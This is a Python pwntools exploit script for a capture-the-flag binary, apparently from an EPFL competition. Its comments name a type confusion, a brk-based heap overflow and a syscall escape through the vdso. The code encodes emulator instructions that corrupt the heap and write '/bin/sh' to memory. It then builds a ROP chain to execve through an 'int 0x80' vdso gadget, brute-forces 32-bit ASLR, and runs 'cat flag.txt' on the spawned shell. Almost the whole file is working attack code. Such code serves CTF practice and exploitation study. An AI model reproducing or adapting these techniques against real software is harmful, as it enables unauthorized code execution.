#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template --host localhost --port 6009 ./chal
from __future__ import annotations
import re
from pwn import *
from dataclasses import dataclass

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or './chal')

host = args.HOST or 'localhost'
docker_id = args.DOCKER
port = int(args.PORT or 5003)

context.terminal = ["tmux", "split", "-h"]


def debug(io, do_pause=False):
    if args.LOCAL:
        gdb.attach(io.pid, exe=exe.path, gdbscript=gdbscript)
    elif args.DOCKER:
        import docker
        procs = docker.from_env().containers.get(
            args.DOCKER).top()["Processes"]

        nspid = procs[0][1]
        elf_pid = procs[-1][1]  # TODO: find better way

        with tempfile.NamedTemporaryFile(prefix='pwnlib-gdbscript-', suffix='.gdb',
                                         delete=False, mode='w+') as tmp:
            tmp.write(gdbscript)
        cmd = ["nsenter", "-U", "-t", nspid, "-n"]
        cmd += ["gdb", "-pid", elf_pid, "-x", tmp.name]
        dbg = util.misc.run_in_new_terminal(cmd)
        sleep(1)
    if do_pause:
        pause()


def start_local(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)


def start_remote(argv=[], *a, **kw):
    '''Connect to the process on the remote host'''
    return connect(host, port)


def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.LOCAL:
        return start_local(argv, *a, **kw)
    else:
        return start_remote(argv, *a, **kw)


# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = f'''
set follow-fork-mode child
gef config libc.assume_version (2,29)
file {exe.path}
set arch auto
br die
#br handle_sys
br *0xf7f4a850
#br free
br exit
continue
'''.format(**locals())


def prompt(m, **kwargs):
    r = kwargs.pop("io", io)
    prefix = kwargs.pop("prefix", prompt_prefix)
    line = kwargs.pop("line", True)
    if prefix is not None:
        if line:
            r.sendlineafter(prefix, m, **kwargs)
        else:
            r.sendafter(prefix, m, **kwargs)
    else:
        if line:
            r.sendline(m, **kwargs)
        else:
            r.send(m, **kwargs)


def prompti(i, **kwargs):
    prompt(f"{i}".encode(), **kwargs)


def cmd(i, **kwargs):
    prefix = kwargs.pop("prefix", cmd_prefix)
    prompti(i, prefix=prefix, **kwargs)


def upk(m, **kwargs):
    return unpack(m, "all", **kwargs)


def printx(**kwargs):
    for k, v in kwargs.items():
        log.critical(f"{k}: {v:#x}")


# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================
# Arch:     i386-32-little
# RELRO:      Full RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        PIE enabled
# Stripped:   No
IMM = 0
REG = 1
MEM = 2

ADD = 0
SUB = 1
MUL = 2
MOV = 3
SYS = 4

BRK = 45


@dataclass(frozen=True)
class Operand:
    tpe: int
    value: int

    def pack(self):
        try:
            return flat([self.tpe, self.value])
        except ValueError:
            return flat([self.tpe, self.value], sign=True)

    @staticmethod
    def imm(v: int) -> Operand:
        return Operand(IMM, v)

    @staticmethod
    def reg(v: int) -> Operand:
        return Operand(REG, v)

    @staticmethod
    def mem(v: int) -> Operand:
        return Operand(MEM, v)


@dataclass(frozen=True)
class Ins:
    op: int
    a: Operand
    b: Operand

    def pack(self):
        return p32(self.op) + self.a.pack() + self.b.pack()


prompt_prefix = b"> "
cmd_prefix = b"> "

# VULN 1: type confusion registers/mem -> BOF from regs to data size
# VULN 2: cfi restricts to emulated syscalls AND to vdso (how convenient!)
# "VULN 3": syscall dipstach escape through vdso
#
# no leak no problem -> 8bit bf aslr on x86 32bit (lol)

vdso = None
io = None

# 0x56558000


def brk(reg_idx: int, amount: int) -> bytes:
    prog = Ins(MOV, Operand(REG, reg_idx), Operand(IMM, BRK)).pack()
    prog += Ins(MOV, Operand(REG, reg_idx+1), Operand(IMM, IMM)).pack()
    prog += Ins(MOV, Operand(REG, reg_idx+2), Operand(IMM, amount)).pack()
    prog += Ins(SYS, Operand(REG, reg_idx), Operand(IMM, 0)).pack()
    return prog


def mem_write_imm(idx: int, imm: int) -> bytes:
    return Ins(MOV, Operand(MEM, idx), Operand(IMM, imm)).pack()


def exploit():
    global vdso
    global io

    vdso_base = 0xf7f32000
    io = start()

    io.recvline()

    if not args.LOCAL and args.GDB:
        debug(io)
        vdso_base = int(input("vdso> "), 0)

    exe.address = vdso_base + 0x2000

    min_data_size = 0x18

    size_a = 0x100
    size_b = 0x200
    size_c = 0x520
    size_d = 0x530
    size_e = 0x110
    size_f = 0x540
    size_g = 0x550
    size_h = 0x560
    size_i = size_a+0x10

    nc_off_cursed = 0x1780

    prog = b""
    prog += brk(0, size_a-min_data_size)
    prog += brk(0, size_b-size_a)
    prog += brk(0, (1 << 32) - (size_b-size_a)-1)
    prog += brk(0, 1)
    prog += brk(0x100-5, (1 << 32) - 1)
    prog += brk(0x100-5, size_a+0x18)
    prog += mem_write_imm(size_a+0x10, exe.sym._IO_2_1_stdout_-nc_off_cursed)
    prog += brk(0, size_b-size_a-0x18)
    prog += brk(0, (1 << 32) - size_b + min_data_size)
    prog += brk(0, size_b - min_data_size)
    prog += brk(0x100-5, (1 << 32) - 1)
    prog += brk(0x100-5, size_b+0x100)
    prog += brk(0x100-5, (1 << 32) - 1)
    prog += brk(0x100-5, 0x18000)

    fastbin_0x20_off = 0x35c + nc_off_cursed
    envion_off = 0x16294 + nc_off_cursed
    ra_off = (1 << 32) - 0x138
    stk_off_off = - 0xe4 + 0xa0 - 0x1090 + 4
    stk_off = ra_off + stk_off_off

    prog += Ins(ADD, Operand(MEM, fastbin_0x20_off),
                Operand(MEM, envion_off)).pack()
    prog += Ins(ADD, Operand(MEM, fastbin_0x20_off),
                Operand(IMM, stk_off-8)).pack()
    prog += Ins(MOV, Operand(MEM, 0), Operand(IMM, 0x6e69622f)).pack()
    prog += Ins(MOV, Operand(MEM, 4), Operand(IMM,   0x68732f)).pack()
    prog += brk(0, (1 << 32) - 0x18000)
    prog += brk(0, min_data_size)
    prog += brk(0, (1 << 32) - min_data_size)
    prog += brk(0, 0x28)
    prog += brk(0x100-5, (1 << 32) - 1)
    prog += brk(0x100-5, 0x2000)

    vdso_gadget = vdso_base + 0x576 if args.HOST else 0x5b5

    rc = [
        exe.address + 0x67686,  # pop eax ; ret ; (1 found)
        0xb,
        exe.address + 0x31c32,  # pop ecx ; pop ebx ; ret ; (1 found)
        0,
        exe.sym._IO_2_1_stdout_-nc_off_cursed,
        exe.address + 0x31c0b,  # pop edx ; ret ; (1 found)
        0,
        vdso_gadget,      # int 0x80 ; (1 found) (VDSO)
    ]

    for i, gadget in list(enumerate(rc))[::-1]:
        prog += mem_write_imm(-stk_off_off+0x40 + 4 * i, gadget)

    for _ in range(0x100 - (len(prog)//20)):
        prog += Ins(ADD, Operand(REG, 0), Operand(IMM, 0)).pack()

        # prog += brk(0, (1 << 32)-size_d + size_b - 8 - 1)

    # prog = Ins(ADD, Operand(REG, 0), Operand(IMM, 0)).pack() * 0xff
    prompt(prog)
    io.sendline("cat flag.txt")
    try:
        l = io.recvline(timeout=1.5)
        io.close()
        return l
    except:
        io.close()
        return b""


d = b""

while b"EPFL" not in d:
    d = exploit()
    if args.GDB:
        break


log.critical(d)
